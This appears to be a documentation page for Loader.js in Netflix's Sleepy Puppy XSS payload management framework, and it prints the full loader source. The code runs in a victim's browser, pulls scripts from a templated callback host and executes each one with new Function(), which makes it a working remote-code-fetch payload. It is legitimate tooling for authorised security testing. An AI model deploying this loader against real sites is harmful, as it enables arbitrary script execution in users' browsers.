# Loader.JS
Loader.js is the actual JavaScript that is loaded when a Payload is fired.  Loader.JS always loads Jquery unless it is already loaded in the browser where the Payload fired.

Loader.js makes a request to the API endpoint `javascript_loader/{{payload}}` to retrieve a list of ordered JavaScripts to execute for the Payload.  JavaScripts execute in order but asynchronous scripts may finish execution at different times.  

The Loader.js file is included below

```javascript
console.log("Sleepy Puppy is a Cross-site Scripting Payload Management Framework")
console.log("Sleepy Puppy JavaScripts will execute in the order they were configured, but may finish execution at different times depending on if the JavaScripts are asyncronous.")
console.log("More information on Sleepy Puppy can be found here: https://github.com/Netflix/sleepy-puppy")
// Always load jQuery regardless of Javascripts
if (typeof jQuery === 'undefined') {

    function getScript(url, success) {
        var script = document.createElement('script');
        script.src = url;

        var head = document.getElementsByTagName('head')[0],
        done = false;

        script.onload = script.onreadystatechange = function () {

            if (!done && (!this.readyState || this.readyState === 'loaded' || this.readyState === 'complete')) {
                done = true;
                success();
                script.onload = script.onreadystatechange = null;
                head.removeChild(script);
            }
        };

        head.appendChild(script);
    }

    getScript('{{callback_protocol}}://{{hostname}}/static/jquery-1.11.3.min.js', function () {
        loader();
    });

} else {
    $(document).ready(loader);
}

function loader () {
    var return_information = [];
    $.ajax({
    type: 'GET',
    url: "{{callback_protocol}}://{{hostname}}/api/javascript_loader/{{payload}}?a={{assessment}}",
    dataType: 'json',
    success: function (data) {
        $.each(data, function(index, element) {
            new Function(element.code)();
            // debug
            // console.log("Sleepy Puppy is executing Javascript " + index)
        });
    }
});
}
```